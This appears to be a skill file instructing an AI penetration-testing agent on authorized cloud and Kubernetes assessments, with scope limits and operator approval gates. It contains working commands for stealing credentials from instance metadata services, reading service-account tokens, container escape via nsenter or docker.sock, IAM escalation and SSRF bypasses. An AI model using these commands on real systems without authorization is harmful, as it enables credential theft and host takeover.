---
name: cloud-security
description: "Invoke this skill when the target is cloud or container infrastructure rather than an app: leaked or found credentials, instance metadata services (IMDS), exposed object storage, IAM privilege escalation, SSRF that reaches a metadata endpoint, container escape preconditions, or an exposed Kubernetes API, kubelet, or etcd. Provider-agnostic (AWS, Azure, GCP, and the Kubernetes layer on any of them)."
---

# Cloud & container security

Hunt the control plane, not the app. One stolen role, one public bucket, or one unauthenticated
kubelet usually ends an engagement faster than any web bug. Everything here runs under an
authorized engagement, with credentials issued for the test, against accounts the engagement
covers. The standing finding quality gates and the adversarial gate in your system prompt apply
throughout.

## Boundaries

- **Metadata endpoints are only usable when the engagement allows the provider host.** The
  sandbox egress proxy denies link-local and metadata addresses (`169.254.169.254`,
  `fd00:ec2::254`, `168.63.129.16`, `100.100.100.200`) by default. A metadata address that is not
  in scope is out of bounds even when an SSRF parameter would reach it. Request the exact host
  with `network_access({"host": "...", "reason": "..."})` and wait for operator approval.
- Use only credentials the engagement issued, or ones found inside the target's own authorized
  assets. Never touch another tenant's account, even when a key leaks into one.
- Prove the lowest-impact thing that shows the permission is real: `sts get-caller-identity`, a
  single `List` call, one object you are authorized to read. No mass downloads.
- Destructive IAM or workload changes (create user, attach admin, update function code) run only
  against a test account, and are reverted or reported, never left in place.
- Do not dump real customer data from a bucket you found open. One redacted object plus the
  listing is the evidence.

## Phase checklists

### Phase 1: credential discovery

- [ ] leaked keys in git history (`gitleaks`, `trufflehog`), JS bundles, `.env` files, CI logs.
- [ ] keys in the target's own artifacts: Docker image layers (`docker save` + `tar tf`), AMI
      user-data, Helm values, Terraform state.
- [ ] identify provider and principal first: `aws sts get-caller-identity`, `az account show`,
      `gcloud auth list`. Record principal and account as facts; never paste the secret.

### Phase 2: instance metadata credential theft

```bash
# AWS, IMDSv2 (fall back to v1 only if v2 is refused)
TOKEN=$(curl -s -X PUT 'http://169.254.169.254/latest/api/token' \
  -H 'X-aws-ec2-metadata-token-ttl-seconds: 60')
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/{role}
# ECS task role: curl -s "$AWS_CONTAINER_CREDENTIALS_FULL_URI"

# Azure
curl -s -H 'Metadata: true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
# GCP
curl -s -H 'Metadata-Flavor: Google' \
  http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
```

- [ ] note which hardening is present (IMDSv2 required, hop limit 1): its absence is the finding.
- [ ] use the token only for a single identity or list call that proves the role.

### Phase 3: exposed object storage

```bash
aws s3 ls s3://{bucket} --no-sign-request
curl -s 'https://storage.googleapis.com/storage/v1/b/{bucket}/o?maxResults=5'
curl -s 'https://{account}.blob.core.windows.net/{container}?restype=container&comp=list&maxresults=5'
```

- [ ] bucket name from DNS (`{bucket}.s3.amazonaws.com`), HTML, JS, or a small wordlist
      permutation set (`/opt/wordlists/` in the image, `./wordlists/` locally).
- [ ] distinguish public-read from public-list from public-write. Prove write with one marker
      object in a test prefix, then delete it.
- [ ] check directory-style listing, static site hosting, and versioning that exposes old
      objects. Azure: `?comp=list` plus a container guess; a 409 means the account exists.

### Phase 4: IAM privilege escalation primitives

```bash
aws iam list-attached-user-policies --user-name {user}
aws iam get-policy-version --policy-arn {arn} --version-id {v}
```

- [ ] `iam:CreatePolicyVersion` / `AttachUserPolicy` / `PutUserPolicy` on self.
- [ ] `iam:PassRole` plus a service that runs with the role (EC2 `RunInstances`, Lambda
      `CreateFunction`, Glue, SageMaker, CloudFormation).
- [ ] `lambda:UpdateFunctionCode` on a function whose role is stronger than yours;
      `iam:CreateAccessKey` on another user; `sts:AssumeRole` on a permissive trust policy.
- [ ] `ssm:SendCommand` to reach an instance with a richer role.
- [ ] Azure/GCP equivalents: role assignment write (`Microsoft.Authorization/roleAssignments/
      write`), service-account key creation (`iam.serviceAccountKeys.create`), actAs
      (`iam.serviceAccounts.actAs`).
- [ ] one hop per finding: prove the chain, stop, revert test-account changes.

### Phase 5: SSRF to metadata chain

- [ ] first prove SSRF reaches something internal (localhost admin panel, metadata 401).
- [ ] try internal-only hosts: `169.254.169.254`, `metadata.google.internal`, `168.63.129.16`.
- [ ] no token needed (`/latest/meta-data/` answers) means IMDSv1 is on; with IMDSv2 required,
      try redirect, `gopher://`, `file://`, DNS rebinding, header injection.
- [ ] a leaked role name in the response is followed by a second request for credentials.
- [ ] metadata reachability is a finding only if the host is in scope; otherwise report the
      internal reach itself. Rebinding needs a host you control in scope; note when absent.

### Phase 6: container escape preconditions

- [ ] `id`, `capsh --print`, `cat /proc/1/cgroup`, `mount`, `ls -l /var/run/docker.sock`.
- [ ] `--privileged` or `CAP_SYS_ADMIN`: mount the host disk and read it.
- [ ] `docker.sock` mounted: `docker ps` from inside is host root.
- [ ] writable `hostPath` mounts (`/etc`, `/var/log`, `/root`), cgroup v1 `release_agent` or
      `core_pattern`, and host PID namespace (`nsenter -t 1 -m -u -i -n -p -- sh`).
- [ ] report the configuration that enables escape; demonstrate it only to a marker file.

### Phase 7: Kubernetes surface

```bash
TOKEN=/var/run/secrets/kubernetes.io/serviceaccount/token   # mounted unless disabled
curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  -H "Authorization: Bearer $(cat $TOKEN)" https://kubernetes.default.svc/api/v1/namespaces
```

- [ ] anonymous auth: `curl -k https://{host}:6443/api/v1/namespaces` (401 vs 200).
- [ ] kubelet `:10250` (`/pods`, exec via `/run/{ns}/{pod}/{ctr}`), `:10255` read-only if
      enabled; etcd `:2379` (`/v2/keys`, or `etcdctl get / --prefix --keys-only`).
- [ ] dashboard or kube-proxy metrics exposed; `/version` fingerprint first.
- [ ] RBAC of a token: `kubectl auth can-i --list --token=$TOKEN --certificate-authority=...`.
- [ ] escalation primitives: `pods/exec`, `pods/create` with a privileged spec, `secrets get`.
      One is enough to report.

## Tools

| Tool | Use | Notes |
|---|---|---|
| curl + jq | metadata, storage, API probes | always available |
| aws / az / gcloud, kubectl | credential use, cluster enumeration | only when installed; verify |
| gitleaks, trufflehog | secret discovery in repos | pip or release binary; check |
| nmap | kubelet, etcd, API server ports | standalone, may be absent |
| pacu, cloudfox | AWS privesc automation | not guaranteed; prefer manual |

Standalone tools come from Kali and are installed only at runtime, so any may be absent. A missing
tool is a gap to report, never a reason to fake output. `python3` is always present and covers most
of this with `urllib.request` and `json`.

## Environment notes for this platform

- Workers run as uid 10001 in a read-only container with egress only through the proxy. Metadata
  and link-local ranges are denied unless the engagement explicitly scopes the provider host.
- Cloud APIs (`s3.amazonaws.com`, `management.azure.com`, `cloudresourcemanager.googleapis.com`)
  are ordinary hosts that need the task's scope. Third-party tool downloads go through the
  operator approval gate in third-party-code-review.

## Completion self-check

- [ ] every credential, principal, and account is identified as a fact, not a guess
- [ ] each finding names the exact permission or misconfiguration and the one call that proved it
- [ ] no real secret, account id, or hostname appears in the report; placeholders only
- [ ] test-account changes were reverted or listed for the operator
